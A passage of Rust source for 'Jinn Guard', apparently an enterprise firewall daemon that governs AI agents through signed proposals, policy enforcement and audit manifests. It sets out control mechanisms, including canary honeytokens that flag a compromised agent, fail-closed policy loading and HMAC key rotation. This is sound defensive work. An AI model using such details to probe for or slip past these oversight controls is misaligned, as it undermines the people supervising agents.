// ts_cli/src/main.rs — Jinn Guard Daemon
//
// Architecture:
//   • UDS server: receives framed HMAC-signed ClientProposal packets
//   • MCP gateway: HTTP/1.1 TCP proxy for JSON-RPC tool calls
//   • Policy hot-reload: SIGHUP + optional periodic fetch from remote server
//   • eBPF LSM: optional kernel telemetry (feature = "kernel_telemetry")

#![cfg(target_os = "linux")]

pub mod ebpf_monitor;
pub mod explainability;
#[cfg(feature = "fleet")]
pub mod fleet_policy;
pub mod governance;
pub mod mcp_gateway;
pub mod metrics;
pub mod provenance_manifest;
pub mod system_immunity;

use anyhow::{Context as AnyhowContext, Result};
use clap::Parser;
use governance::{
    AgentLineage, AuditLogger, CapabilityProfile, ClientProposal, CombinedSemanticService,
    ConstraintSet, ExecutionBroker, ExecutionRequest, IntentClass, LineageRegistry,
    ObservationRecord, PolicyDecision, PolicyGeneration, ProposedAction, RiskAssessment,
    RootAiRemote, SemanticAnalysisService, SemanticIntent,
};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::{HashMap, HashSet};
use std::fs;
use std::net::IpAddr;
use std::os::unix::fs::{FileTypeExt, PermissionsExt};
use std::os::unix::io::AsRawFd;
use std::path::Path;
use std::sync::{Arc, Mutex};
#[cfg(feature = "kernel_telemetry")]
use std::thread;
use std::time::{Duration, SystemTime, UNIX_EPOCH};
use tokio::io::{AsyncRead, AsyncReadExt, AsyncWriteExt};
use tokio::net::UnixListener;
use tokio::signal::unix::{signal, SignalKind};
use tokio::time::timeout;
use ts_checker::PolicyEngine;
use ts_wire::{BodyReject, FrameReject, SignedEnvelope};
use z3::{Config as Z3Config, Context as Z3Context};

use ebpf_monitor::{LsmRequest, LsmRequestType, Verdict};

#[cfg(feature = "kernel_telemetry")]
use ebpf_monitor::LsmPathResolutionCache;

#[derive(Default)]
pub(crate) struct TelemetryStoreData {
    pub events: HashMap<u32, Vec<KernelTelemetryEvent>>,
    #[allow(dead_code)]
    pub ppid_map: HashMap<u32, u32>,
}

impl TelemetryStoreData {
    #[allow(dead_code)]
    pub fn root_pid(&self, mut pid: u32) -> u32 {
        let mut depth = 0;
        while let Some(&ppid) = self.ppid_map.get(&pid) {
            if ppid == 0 || depth > 32 {
                break;
            }
            pid = ppid;
            depth += 1;
        }
        pid
    }
}

pub(crate) type TelemetryStore = Arc<Mutex<TelemetryStoreData>>;

#[derive(Debug, Clone)]
pub(crate) struct KernelTelemetryEvent {
    #[allow(dead_code)]
    pub event_type: String,
    #[allow(dead_code)]
    pub resource: String,
    pub denied: bool,
    #[allow(dead_code)]
    pub ppid: u32,
}

// ---------------------------------------------------------------------------
// CLI arguments
// ---------------------------------------------------------------------------

#[derive(Parser, Debug, Clone)]
#[command(
    name = "jinnguard",
    version,
    about = "Jinn Guard — Enterprise AI Agent Firewall"
)]
struct CliArgs {
    /// UNIX domain socket path
    #[arg(long, default_value = "/run/jinnguard/jinnguard.sock")]
    socket_path: String,
    /// Optional socket permissions as an octal mode such as 0660 or 0770
    #[arg(long)]
    socket_mode: Option<String>,
    /// Lineage registry persistence file
    #[arg(long, default_value = "/var/lib/jinnguard/lineage.json")]
    lineage_file: String,
    /// Audit log path
    #[arg(long, default_value = "/var/log/jinnguard/audit.log")]
    audit_log: String,
    /// Policy YAML file
    #[arg(long, default_value = "/etc/jinnguard/policy.yaml")]
    policy_file: String,
    /// HMAC secret file (raw bytes)
    #[arg(long, env = "JINNGUARD_SECRET_FILE")]
    secret_file: Option<String>,
    /// Previous HMAC secret file accepted only during a rotation grace window.
    #[arg(long, env = "JINNGUARD_PREVIOUS_SECRET_FILE")]
    previous_secret_file: Option<String>,
    /// Unix epoch seconds when --previous-secret-file stops verifying.
    #[arg(long, env = "JINNGUARD_PREVIOUS_SECRET_VALID_UNTIL")]
    previous_secret_valid_until: Option<u64>,
    /// Directory of per-agent HMAC secret files. Each regular file name is an
    /// agent_id; its contents are the key required to sign as that agent.
    #[arg(long, env = "JINNGUARD_AGENT_SECRET_DIR")]
    agent_secret_dir: Option<String>,
    /// Allow anonymous agents regardless of policy setting
    #[arg(long, default_value_t = false)]
    allow_anonymous: bool,
    /// #62 Action Manifest v0: enable Ed25519-signed per-action provenance. Path
    /// to the 32-byte runtime signing key (hex); generated `0600` on first use.
    /// When set, every committed audit entry is recorded to a signed manifest
    /// sidecar (`<audit-log>.manifests`) with the pubkey at `<...>.manifests.pub`.
    #[arg(long, env = "JINNGUARD_MANIFEST_KEY")]
    manifest_key: Option<String>,
    /// #62 Emit a detached signature per action (heavier storage) in addition to
    /// the default checkpoint signing. Off by default — checkpoints give the same
    /// non-repudiation at a fraction of the storage.
    #[arg(long, env = "JINNGUARD_MANIFEST_PER_ACTION", default_value_t = false)]
    manifest_per_action: bool,
    /// #62 Entries per signed checkpoint (checkpoint mode). 0 uses the built-in
    /// default. Ignored in per-action mode.
    #[arg(
        long,
        env = "JINNGUARD_MANIFEST_CHECKPOINT_INTERVAL",
        default_value_t = 0
    )]
    manifest_checkpoint_interval: u64,
    /// #62 One-shot verifier: validate the chain, signature authenticity, and
    /// coverage for the given audit-log path, print a report, and exit (does not
    /// start the daemon). Exit code is non-zero on any failure.
    #[arg(long)]
    verify_manifests: Option<String>,
    /// #62 Trusted Ed25519 manifest public key (64 hex chars), supplied
    /// out-of-band, to pin `--verify-manifests` against. STRONGLY RECOMMENDED: an
    /// attacker who can rewrite the audit log can also rewrite the in-directory
    /// `<log>.manifests.pub`, so without a pinned key the verifier only proves
    /// self-consistency, not authenticity. The genuine key is printed at daemon
    /// startup and published in `<log>.manifests.pub` on a trusted host.
    #[arg(long)]
    manifest_pubkey: Option<String>,
    /// MCP gateway TCP port
    #[arg(long, default_value_t = false)]
    enable_mcp: bool,
    /// MCP gateway bind address. Loopback by default; non-loopback requires mTLS.
    #[arg(long, default_value = "127.0.0.1")]
    mcp_bind: String,
    /// MCP gateway TCP port
    #[arg(long, default_value_t = 4750)]
    mcp_port: u16,
    /// MCP upstream server address
    #[arg(long, default_value = "127.0.0.1:3000")]
    mcp_upstream: String,
    /// MCP gateway mTLS: PEM server certificate chain. Set together with
    /// --mcp-tls-key and --mcp-tls-ca to require client certificates (mTLS);
    /// when unset the gateway listens in plaintext.
    #[arg(long)]
    mcp_tls_cert: Option<String>,
    /// MCP gateway mTLS: PEM server private key (pairs with --mcp-tls-cert).
    #[arg(long)]
    mcp_tls_key: Option<String>,
    /// MCP gateway mTLS: PEM CA bundle used to verify connecting clients.
    #[arg(long)]
    mcp_tls_ca: Option<String>,
    /// Remote policy server URL (HTTPS)
    #[arg(long)]
    policy_server: Option<String>,
    /// Optional local RootAI semantic scorer Unix socket. Mutually exclusive
    /// with --rootai-url. If unavailable, the daemon uses degraded heuristic
    /// fallback so configured scorer failure cannot lower risk.
    #[arg(long)]
    rootai_socket: Option<String>,
    /// Optional remote RootAI semantic scorer URL. Requires
    /// --rootai-tls-cert, --rootai-tls-key and --rootai-tls-ca together.
    #[arg(long)]
    rootai_url: Option<String>,
    /// RootAI remote mTLS client certificate chain PEM.
    #[arg(long)]
    rootai_tls_cert: Option<String>,
    /// RootAI remote mTLS client private key PEM.
    #[arg(long)]
    rootai_tls_key: Option<String>,
    /// RootAI remote mTLS CA bundle PEM used to verify the scorer endpoint.
    #[arg(long)]
    rootai_tls_ca: Option<String>,
    /// Policy refresh interval in seconds
    #[arg(long, default_value_t = 60)]
    policy_refresh_secs: u64,
    /// Signed fleet-policy bundle URL (open-core integration hook). The daemon
    /// pulls a signed, versioned `PolicyBundle`, verifies its HMAC-SHA256
    /// signature, enforces rollback protection, and hot-reloads it. The bundle
    /// *server* (the fleet control plane) is external and pluggable — it is
    /// deliberately not part of this open agent; this flag is the stable
    /// integration point a fleet manager connects to. Compiled only with the
    /// `fleet` feature (part of the `enterprise` build).
    #[cfg(feature = "fleet")]
    #[arg(long)]
    fleet_policy_url: Option<String>,
    /// Required separate key file used to verify fleet bundle signatures when
    /// --fleet-policy-url is set. It must not equal the admission secret.
    #[cfg(feature = "fleet")]
    #[arg(long)]
    fleet_secret_file: Option<String>,
    /// Optional path to cache the last verified fleet bundle, for offline
    /// restart (the agent keeps enforcing the cached policy if the control
    /// plane is unreachable).
    #[cfg(feature = "fleet")]
    #[arg(long)]
    fleet_policy_cache: Option<String>,
    /// Durable monotonic rollback floor for accepted fleet bundle versions.
    #[cfg(feature = "fleet")]
    #[arg(long, default_value = "/var/lib/jinnguard/fleet-rollback-floor")]
    fleet_rollback_state: String,
}

// ---------------------------------------------------------------------------
// Policy configuration (loaded from YAML)
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct AgentNodePolicy {
    pub id: String,
    pub privilege_tier: u32,
    #[serde(default)]
    pub max_sequence_quota: u64,
    /// Optional UID allowlist for this signed `agent_id`. Empty preserves the
    /// legacy shared-secret behavior; non-empty binds the agent id to local
    /// Unix peer identities observed via SO_PEERCRED.
    #[serde(default)]
    pub allowed_peer_uids: Vec<u32>,
    #[serde(default)]
    pub allowed_intents: Vec<String>,
    #[serde(default)]
    pub allowed_executables: Vec<String>,
    #[serde(default)]
    pub denied_write_paths: Vec<String>,
    #[serde(default)]
    pub denied_unlink_paths: Vec<String>,
    #[serde(default)]
    pub denied_dns_domains: Vec<String>,
    #[serde(default)]
    pub invariants: Vec<String>,
}

#[derive(Debug, Clone, Default, Deserialize, Serialize)]
pub struct NetworkPolicy {
    #[serde(default)]
    pub default_deny: bool,
    #[serde(default)]
    pub allowed_ips: Vec<String>,
    #[serde(default)]
    pub denied_ips: Vec<String>,
    #[serde(default)]
    pub allowed_unix_sockets: Vec<String>,
    /// #56: when true, governed-scope AF_UNIX connects are deny-by-default —
    /// only `allowed_unix_sockets` (plus the Jinn Guard control socket, always
    /// permitted for anti-lockout) may be reached. Independent of `default_deny`.
    #[serde(default)]
    pub unix_default_deny: bool,
}

#[derive(Debug, Clone, Default, Deserialize, Serialize)]
pub struct RuntimePolicy {
    #[serde(default)]
    pub deny_root_peers: bool,
    #[serde(default)]
    pub allowed_peer_uids: Vec<u32>,
    #[serde(default)]
    pub require_brokered_execution: bool,
    #[serde(default)]
    pub require_sandbox_namespace: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PolicyConfig {
    pub upper_safety_boundary: f64,
    pub minimum_trust_score: f64,
    pub agent_nodes: HashMap<String, AgentNodePolicy>,
    pub deny_anonymous_agents: bool,
    pub allow_anonymous_override: bool,
    #[allow(dead_code)]
    pub network_policy: NetworkPolicy,
    pub runtime_policy: RuntimePolicy,
    #[allow(dead_code)]
    pub fleet_policy_min_version: u64,
    #[allow(dead_code)]
    pub accept_cross_machine_lineage: bool,
    /// Decoy ("canary") resource identifiers. A governed proposal that references
    /// any of these honeytokens trips the tripwire and is denied before the
    /// allowlist is consulted — no legitimate intent ever names a canary, so a
    /// single hit is treated as a compromise/probe signal.
    pub canary_resources: Vec<String>,
}

#[derive(Debug, Deserialize)]
struct PolicyYaml {
    #[serde(default = "default_ceiling")]
    global_safety_ceiling: f64,
    #[serde(default)]
    agent_nodes: Vec<AgentNodePolicy>,
    #[serde(default)]
    deny_anonymous: bool,
    #[serde(default)]
    deny_anonymous_agents: bool,
    #[serde(default)]
    network_policy: NetworkPolicy,
    #[serde(default)]
    runtime_policy: RuntimePolicy,
    #[serde(default)]
    fleet_policy_min_version: u64,
    #[serde(default)]
    accept_cross_machine_lineage: bool,
    #[serde(default)]
    enforcement_scope: EnforcementScopeYaml,
    /// Decoy resource identifiers watched by the canary tripwire (WS3).
    #[serde(default)]
    canary_resources: Vec<String>,
}

#[derive(Debug, Default, Deserialize)]
struct EnforcementScopeYaml {
    /// Absolute path prefixes that Jinn Guard governs in addition to the
    /// built-in test scope. Base-system prefixes are rejected at install time.
    #[serde(default)]
    governed_path_prefixes: Vec<String>,
}

fn default_ceiling() -> f64 {
    95.0
}

fn validate_policy_yaml(yaml: &PolicyYaml) -> Result<()> {
    if !yaml.global_safety_ceiling.is_finite()
        || !(0.0..=100.0).contains(&yaml.global_safety_ceiling)
    {
        anyhow::bail!(
            "policy validation failed: global_safety_ceiling must be finite and within 0..=100"
        );
    }

    let mut ids = HashSet::new();
    for node in &yaml.agent_nodes {
        if !valid_agent_secret_id(&node.id) {
            anyhow::bail!(
                "policy validation failed: agent_nodes[].id {:?} is empty or invalid",
                node.id
            );
        }
        if !ids.insert(node.id.clone()) {
            anyhow::bail!(
                "policy validation failed: duplicate agent_nodes[].id {:?}",
                node.id
            );
        }
        for invariant in &node.invariants {
            validate_policy_invariant_expression(invariant)?;
        }
    }

    for prefix in &yaml.enforcement_scope.governed_path_prefixes {
        validate_governed_scope_prefix(prefix)?;
    }
    validate_network_ip_entries(
        "network_policy.allowed_ips",
        &yaml.network_policy.allowed_ips,
    )?;
    validate_network_ip_entries("network_policy.denied_ips", &yaml.network_policy.denied_ips)?;
    validate_string_entries(
        "network_policy.allowed_unix_sockets",
        &yaml.network_policy.allowed_unix_sockets,
    )?;

    Ok(())
}

fn validate_string_entries(field: &str, entries: &[String]) -> Result<()> {
    for entry in entries {
        let trimmed = entry.trim();
        if trimmed.is_empty() || trimmed.bytes().any(|b| b == 0 || b == b'\r' || b == b'\n') {
            anyhow::bail!("policy validation failed: {field} contains an invalid entry");
        }
    }
    Ok(())
}

fn validate_network_ip_entries(field: &str, entries: &[String]) -> Result<()> {
    validate_string_entries(field, entries)?;
    for entry in entries {
        if parse_policy_ip_entry(entry).is_none() {
            anyhow::bail!(
                "policy validation failed: {field} contains unsupported IP entry {:?}",
                entry
            );
        }
    }
    Ok(())
}

fn parse_policy_ip_entry(entry: &str) -> Option<IpAddr> {
    let trimmed = entry.trim();
    if trimmed.is_empty() {
        return None;
    }
    let host = if let Some(stripped) = trimmed.strip_prefix('[') {
        stripped.split_once(']').map(|(host, _)| host)?
    } else if let Ok(ip) = trimmed.parse::<IpAddr>() {
        return Some(ip);
    } else {
        trimmed
            .rsplit_once(':')
            .map(|(host, _)| host)
            .unwrap_or(trimmed)
    };
    host.parse::<IpAddr>().ok()
}

fn validate_governed_scope_prefix(prefix: &str) -> Result<()> {
    let trimmed = prefix.trim();
    if trimmed.is_empty()
        || !trimmed.starts_with('/')
        || trimmed.contains('\0')
        || is_base_system_path(trimmed)
    {
        anyhow::bail!(
            "policy validation failed: unsafe governed_path_prefix {:?}",
            prefix
        );
    }
    Ok(())
}

fn validate_policy_invariant_expression(invariant: &str) -> Result<()> {
    let (lhs, _op, rhs) = parse_policy_invariant(invariant).ok_or_else(|| {
        anyhow::anyhow!("policy validation failed: cannot parse invariant {invariant:?}")
    })?;
    if !valid_invariant_variable(lhs) {
        anyhow::bail!(
            "policy validation failed: invalid invariant variable {:?} in {:?}",
            lhs,
            invariant
        );
    }
    let rhs_value = match rhs {
        "true" | "false" => 0.0,
        other => other.parse::<f64>().map_err(|_| {
            anyhow::anyhow!(
                "policy validation failed: invalid invariant literal {:?} in {:?}",
                rhs,
                invariant
            )
        })?,
    };
    const Z3_FIXED_POINT_LIMIT: f64 = i32::MAX as f64 / 1_000_000.0;
    if !rhs_value.is_finite()
        || rhs_value > Z3_FIXED_POINT_LIMIT
        || rhs_value < -Z3_FIXED_POINT_LIMIT
    {
        anyhow::bail!(
            "policy validation failed: invariant literal {:?} is outside Z3 fixed-point range",
            rhs
        );
    }
    Ok(())
}

fn parse_policy_invariant(invariant: &str) -> Option<(&str, &str, &str)> {
    for op in ["<=", ">=", "==", "<", ">"] {
        if let Some(pos) = invariant.find(op) {
            let lhs = invariant[..pos].trim();
            let rhs = invariant[pos + op.len()..].trim();
            if !lhs.is_empty() && !rhs.is_empty() {
                return Some((lhs, op, rhs));
            }
        }
    }
    None
}

fn valid_invariant_variable(name: &str) -> bool {
    let mut chars = name.chars();
    chars
        .next()
        .is_some_and(|ch| ch.is_ascii_alphabetic() || ch == '_')
        && chars.all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
}

fn policy_config_from_yaml(yaml: PolicyYaml, allow_anonymous_override: bool) -> PolicyConfig {
    let agent_nodes: HashMap<String, AgentNodePolicy> = yaml
        .agent_nodes
        .into_iter()
        .map(|n| (n.id.clone(), n))
        .collect();
    PolicyConfig {
        upper_safety_boundary: yaml.global_safety_ceiling,
        minimum_trust_score: 100.0 - yaml.global_safety_ceiling,
        agent_nodes,
        // Support both field names for compatibility
        deny_anonymous_agents: yaml.deny_anonymous_agents || yaml.deny_anonymous,
        allow_anonymous_override,
        network_policy: yaml.network_policy,
        runtime_policy: yaml.runtime_policy,
        fleet_policy_min_version: yaml.fleet_policy_min_version,
        accept_cross_machine_lineage: yaml.accept_cross_machine_lineage,
        canary_resources: yaml.canary_resources,
    }
}

fn parse_policy_content(content: &str, allow_anonymous_override: bool) -> Result<PolicyConfig> {
    let yaml = serde_yaml::from_str::<PolicyYaml>(content).context("invalid policy YAML")?;
    validate_policy_yaml(&yaml)?;
    let scope = yaml.enforcement_scope.governed_path_prefixes.clone();
    let policy = policy_config_from_yaml(yaml, allow_anonymous_override);
    // Sync the process-wide enforcement scope only after a successful parse. A
    // malformed hot-reload must keep the last good active policy and scope.
    set_governed_scope_prefixes(&scope);
    Ok(policy)
}

fn try_load_policy_from_path(
    policy_file: &str,
    allow_anonymous_override: bool,
) -> Result<PolicyConfig> {
    let content = fs::read_to_string(policy_file)
        .with_context(|| format!("failed to read policy file {policy_file:?}"))?;
    parse_policy_content(&content, allow_anonymous_override)
}

fn load_policy_from_path(policy_file: &str) -> PolicyConfig {
    if let Ok(policy) = try_load_policy_from_path(policy_file, false) {
        return policy;
    }
    // JG-RT-L6a: no readable/valid policy at startup. This USED to drop to a
    // PERMISSIVE default (deny_anonymous_agents=false), silently failing OPEN — a
    // missing or MALFORMED policy would then admit unregistered agents. That is
    // asymmetric with the hot-reload path, which keeps the last-good policy on
    // error. Fail CLOSED instead: deny anonymous agents by default and warn
    // loudly. Local dev can restore the old permissive default explicitly with
    // JINNGUARD_PERMISSIVE_STARTUP_DEFAULT=1. (An operator who genuinely wants
    // open access still passes --allow-anonymous, which layers on top.)
    set_governed_scope_prefixes(&[]);

    let permissive = std::env::var("JINNGUARD_PERMISSIVE_STARTUP_DEFAULT")
        .map(|v| v == "1" || v.eq_ignore_ascii_case("true"))
        .unwrap_or(false);
    let reason = if std::path::Path::new(policy_file).exists() {
        "unreadable or MALFORMED"
    } else {
        "missing"
    };
    if permissive {
        eprintln!(
            "[startup][WARN] policy file {policy_file:?} is {reason}; \
             JINNGUARD_PERMISSIVE_STARTUP_DEFAULT is set -> using the PERMISSIVE \
             default (deny_anonymous_agents=false). Do NOT use this in production."
        );
    } else {
        eprintln!(
            "[startup][WARN] policy file {policy_file:?} is {reason}; failing CLOSED \
             to a restrictive default (deny_anonymous_agents=true). Fix the policy \
             file, or set JINNGUARD_PERMISSIVE_STARTUP_DEFAULT=1 for local dev."
        );
    }
    PolicyConfig {
        upper_safety_boundary: 75.0,
        minimum_trust_score: 25.0,
        agent_nodes: HashMap::new(),
        deny_anonymous_agents: !permissive,
        allow_anonymous_override: false,
        network_policy: NetworkPolicy::default(),
        runtime_policy: RuntimePolicy::default(),
        fleet_policy_min_version: 0,
        accept_cross_machine_lineage: false,
        canary_resources: Vec::new(),
    }
}

fn parse_mcp_bind_addr(bind: &str) -> Result<IpAddr> {
    bind.parse::<IpAddr>().with_context(|| {
        format!("invalid --mcp-bind address {bind:?}; use an IPv4 or IPv6 address")
    })
}

fn mcp_bind_requires_tls(ip: IpAddr) -> bool {
    !ip.is_loopback()
}

fn validate_policy_server_url(policy_url: &str) -> Result<()> {
    let url = reqwest::Url::parse(policy_url)
        .with_context(|| format!("invalid --policy-server URL {policy_url:?}"))?;
    if url.scheme() != "https" {
        anyhow::bail!("--policy-server must use https://");
    }
    if !url.username().is_empty() || url.password().is_some() {
        anyhow::bail!("--policy-server must not embed credentials in the URL");
    }
    Ok(())
}

/// Parse policy YAML *content* (e.g., the `policy_yaml` field of a verified
/// fleet bundle) into a `PolicyConfig`, applying the same enforcement-scope
/// sync as a file load. Returns `None` when the content is not valid policy
/// YAML, so a malformed push leaves the current policy untouched.
#[cfg(feature = "fleet")]
fn parse_policy_yaml(content: &str, allow_anonymous: bool) -> Option<PolicyConfig> {
    parse_policy_content(content, allow_anonymous).ok()
}

#[cfg(feature = "fleet")]
fn load_fleet_rollback_floor(path: &str) -> Option<u64> {
    fs::read_to_string(path)
        .ok()
        .and_then(|content| content.trim().parse::<u64>().ok())
}

#[cfg(feature = "fleet")]
fn store_fleet_rollback_floor(path: &str, version: u64) -> Result<()> {
    let path = Path::new(path);
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).with_context(|| {
            format!(
                "failed to create fleet rollback state directory {}",
                parent.display()
            )
        })?;
    }
    let tmp = path.with_extension("tmp");
    fs::write(&tmp, format!("{version}\n"))
        .with_context(|| format!("failed to write fleet rollback state {}", tmp.display()))?;
    fs::rename(&tmp, path).with_context(|| {
        format!(
            "failed to atomically replace fleet rollback state {}",
            path.display()
        )
    })?;
    Ok(())
}

fn ensure_control_socket_allowlist(policy: &mut PolicyConfig, socket_path: &str) {
    let socket_path = socket_path.trim();
    if socket_path.is_empty() {
        return;
    }
    if !policy
        .network_policy
        .allowed_unix_sockets
        .iter()
        .any(|allowed| allowed == socket_path)
    {
        policy
            .network_policy
            .allowed_unix_sockets
            .push(socket_path.to_string());
    }
}

// ---------------------------------------------------------------------------
// Runtime secret
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum AdmissionKeyMatch {
    Current,
    Previous,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum EnvelopeKeyMatch {
    Admission(AdmissionKeyMatch),
    AgentSpecific,
}

#[derive(Debug, Clone)]
struct PreviousAdmissionKey {
    secret: Vec<u8>,
    valid_until_epoch_secs: u64,
}

#[derive(Debug, Clone)]
pub(crate) struct AdmissionKeyset {
    current: Vec<u8>,
    previous: Option<PreviousAdmissionKey>,
}

impl AdmissionKeyset {
    fn new(current: Vec<u8>, previous: Option<PreviousAdmissionKey>) -> Result<Self> {
        if current.is_empty() {
            return Err(anyhow::anyhow!("current HMAC secret is empty"));
        }
        if let Some(previous_key) = previous.as_ref() {
            if previous_key.secret.is_empty() {
                return Err(anyhow::anyhow!("previous HMAC secret is empty"));
            }
            if previous_key.secret == current {
                return Err(anyhow::anyhow!(
                    "previous HMAC secret must differ from current secret"
                ));
            }
        }
        Ok(Self { current, previous })
    }

    fn current_secret(&self) -> &[u8] {
        &self.current
    }

    fn previous_valid_until(&self) -> Option<u64> {
        self.previous
            .as_ref()
            .map(|previous| previous.valid_until_epoch_secs)
    }

    fn verify_envelope(&self, envelope: &SignedEnvelope) -> Option<AdmissionKeyMatch> {
        self.verify_envelope_at(envelope, current_unix_epoch_secs())
    }

    fn verify_envelope_at(
        &self,
        envelope: &SignedEnvelope,
        now_epoch_secs: u64,
    ) -> Option<AdmissionKeyMatch> {
        if ts_wire::verify_envelope(envelope, &self.current) {
            return Some(AdmissionKeyMatch::Current);
        }
        let previous = self.previous.as_ref()?;
        if now_epoch_secs <= previous.valid_until_epoch_secs
            && ts_wire::verify_envelope(envelope, &previous.secret)
        {
            return Some(AdmissionKeyMatch::Previous);
        }
        None
    }
}

#[derive(Debug, Clone, Default)]
pub(crate) struct AgentSecretStore {
    secrets: HashMap<String, Vec<u8>>,
}

impl AgentSecretStore {
    fn empty() -> Self {
        Self {
            secrets: HashMap::new(),
        }
    }

    fn load_from_dir(dir: Option<&str>) -> Result<Self> {
        let Some(dir) = dir else {
            return Ok(Self::empty());
        };
        let mut secrets = HashMap::new();
        for entry in fs::read_dir(dir)
            .with_context(|| format!("failed to read per-agent secret dir {dir}"))?
        {
            let entry =
                entry.with_context(|| format!("failed to scan per-agent secret dir {dir}"))?;
            let file_type = entry.file_type().with_context(|| {
                format!(
                    "failed to stat per-agent secret file {}",
                    entry.path().display()
                )
            })?;
            if !file_type.is_file() {
                continue;
            }
            let agent_id = entry.file_name().into_string().map_err(|_| {
                anyhow::anyhow!(
                    "per-agent secret file name is not UTF-8: {}",
                    entry.path().display()
                )
            })?;
            if !valid_agent_secret_id(&agent_id) {
                anyhow::bail!("invalid per-agent secret file name {agent_id:?}");
            }
            let secret = read_secret_path(&entry.path())?;
            if secret.is_empty() {
                anyhow::bail!("per-agent HMAC secret for {agent_id:?} is empty");
            }
            secrets.insert(agent_id, secret);
        }
        Ok(Self { secrets })
    }

    fn secret_for(&self, agent_id: Option<&str>) -> Option<&[u8]> {
        self.secrets.get(agent_id?).map(Vec::as_slice)
    }

    fn verify_envelope(
        &self,
        agent_id: Option<&str>,
        envelope: &SignedEnvelope,
        admission_keys: &AdmissionKeyset,
    ) -> Option<EnvelopeKeyMatch> {
        if let Some(agent_secret) = self.secret_for(agent_id) {
            return ts_wire::verify_envelope(envelope, agent_secret)
                .then_some(EnvelopeKeyMatch::AgentSpecific);
        }
        admission_keys
            .verify_envelope(envelope)
            .map(EnvelopeKeyMatch::Admission)
    }

    fn len(&self) -> usize {
        self.secrets.len()
    }
}

fn valid_agent_secret_id(agent_id: &str) -> bool {
    !agent_id.is_empty()
        && agent_id == agent_id.trim()
        && agent_id != "."
        && agent_id != ".."
        && !agent_id.contains('/')
        && !agent_id.contains('\0')
        && !agent_id.chars().any(char::is_control)
}

pub(crate) fn get_runtime_secret() -> Result<Vec<u8>> {
    std::env::var("JINN_GUARD_SECRET")
        .map(|s| s.into_bytes())
        .map_err(|_| anyhow::anyhow!("CRITICAL: JINN_GUARD_SECRET register is uninitialized."))
}

fn current_unix_epoch_secs() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs()
}

fn trim_secret_bytes(bytes: &[u8]) -> Vec<u8> {
    bytes
        .iter()
        .rposition(|&b| b != b'\n' && b != b'\r' && b != b' ')
        .map(|i| bytes[..=i].to_vec())
        .unwrap_or_else(|| bytes.to_vec())
}

fn read_secret_path(path: &Path) -> Result<Vec<u8>> {
    fs::read(path)
        .map(|bytes| trim_secret_bytes(&bytes))
        .with_context(|| format!("failed to read HMAC secret file {}", path.display()))
}

fn read_secret_file(path: &str) -> Result<Vec<u8>> {
    read_secret_path(Path::new(path))
}

fn load_required_secret(path: Option<&str>) -> Result<Vec<u8>> {
    if let Some(path) = path {
        if let Ok(secret) = read_secret_file(path) {
            return Ok(secret);
        }
    }
    // Fall back to env var / kernel keyring-backed runtime secret.
    get_runtime_secret()
}

#[cfg(feature = "fleet")]
fn load_fleet_secret_file(path: &str) -> Vec<u8> {
    let secret = read_secret_file(path).unwrap_or_else(|err| {
        exit_codes::fatal(
            exit_codes::EX_CONFIG,
            "FLEET_SECRET_CONFIG",
            &format!("failed to read --fleet-secret-file: {err:#}"),
        )
    });
    if secret.is_empty() {
        exit_codes::fatal(
            exit_codes::EX_CONFIG,
            "FLEET_SECRET_CONFIG",
            "--fleet-secret-file must not be empty",
        );
    }
    secret
}

fn validate_previous_secret_config(
    previous_path: Option<&str>,
    previous_valid_until: Option<u64>,
) -> Result<()> {
    match (previous_path, previous_valid_until) {
        (None, None) | (Some(_), Some(_)) => Ok(()),
        _ => {
            Err(anyhow::anyhow!(
                "HMAC rotation requires --previous-secret-file and --previous-secret-valid-until together"
            ))
        }
    }
}

#[cfg(test)]
fn try_load_admission_keyset(
    current_path: Option<&str>,
    previous_path: Option<&str>,
    previous_valid_until: Option<u64>,
) -> Result<AdmissionKeyset> {
    validate_previous_secret_config(previous_path, previous_valid_until)?;

    let current = load_required_secret(current_path).map_err(|_| {
        anyhow::anyhow!("No HMAC secret. Use --secret-file or configure the kernel keyring.")
    })?;
    let previous = match (previous_path, previous_valid_until) {
        (Some(path), Some(valid_until_epoch_secs)) => Some(PreviousAdmissionKey {
            secret: read_secret_file(path)?,
            valid_until_epoch_secs,
        }),
        _ => None,
    };

    AdmissionKeyset::new(current, previous)
}

fn load_admission_keyset(
    current_path: Option<&str>,
    previous_path: Option<&str>,
    previous_valid_until: Option<u64>,
) -> AdmissionKeyset {
    if let Err(err) = validate_previous_secret_config(previous_path, previous_valid_until) {
        exit_codes::fatal(
            exit_codes::EX_CONFIG,
            "SECRET_ROTATION_CONFIG",
            &format!("{err:#}"),
        );
    }

    let current = load_required_secret(current_path).unwrap_or_else(|_| {
        exit_codes::fatal(
            exit_codes::EX_CONFIG,
            "SECRET_MISSING",
            "No HMAC secret. Use --secret-file or configure the kernel keyring.",
        )
    });
    let previous = match (previous_path, previous_valid_until) {
        (Some(path), Some(valid_until_epoch_secs)) => {
            let secret = read_secret_file(path).unwrap_or_else(|err| {
                exit_codes::fatal(
                    exit_codes::EX_CONFIG,
                    "SECRET_ROTATION_CONFIG",
                    &format!("{err:#}"),
                )
            });
            Some(PreviousAdmissionKey {
                secret,
                valid_until_epoch_secs,
            })
        }
        _ => None,
    };

    AdmissionKeyset::new(current, previous).unwrap_or_else(|err| {
        exit_codes::fatal(
            exit_codes::EX_CONFIG,
            "SECRET_ROTATION_CONFIG",
            &format!("{err:#}"),
        )
    })
}

// ---------------------------------------------------------------------------
// Wire decoding (frame + signed envelope) lives in the `ts_wire` crate so the
// externally reachable parsers can be fuzzed in isolation; the daemon calls
// them below. See ts_wire::{decode_frame_header, classify_frame_header,
// parse_body, verify_envelope}.
// ---------------------------------------------------------------------------

/// Upper bound on remembered replay nonces. At ~40 bytes/entry this caps the
/// replay cache near ~40 MB; the effective replay window stays at the last
/// MAX_REPLAY_ENTRIES accepted proposals — far beyond any in-flight reuse.
const MAX_REPLAY_ENTRIES: usize = 1 << 20;

/// Bounded replay cache (JG-RT-002). Remembers recently-seen
/// `(agent, sequence_counter)` pairs so a replayed proposal is rejected, while
